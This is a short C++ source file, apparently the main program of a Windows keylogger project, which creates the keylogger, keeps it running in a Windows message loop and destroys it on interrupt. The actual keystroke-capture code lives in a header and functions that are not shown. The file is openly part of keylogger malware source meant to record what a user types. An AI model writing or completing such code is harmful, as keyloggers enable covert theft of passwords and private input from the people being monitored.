#include "winkey.hpp"

// thanks to github@ecaceres

void HandleSignal(int sig) {
	std::cout << "HandleSignal" << std::endl;
	DestroyKeyLogger();
	exit(sig);
}

int main(void) {
	TCHAR workingDirectory[MAX_PATH] = {0};

	GetCurrentDirectory(MAX_PATH, workingDirectory);
	GetCurrentDirectory(MAX_PATH, workingDirectory);

	std::cout << "Working directory: " << workingDirectory << std::endl;

	signal(SIGINT, &HandleSignal);

	if (CreateKeyLogger() != EXIT_SUCCESS) {
		DestroyKeyLogger();
		return (1);
	}

	MSG message;
	while (GetMessage(&message, NULL, 0, 0)) {
		TranslateMessage(&message);
		DispatchMessage(&message);
	}

	DestroyKeyLogger();
	return (1);
}
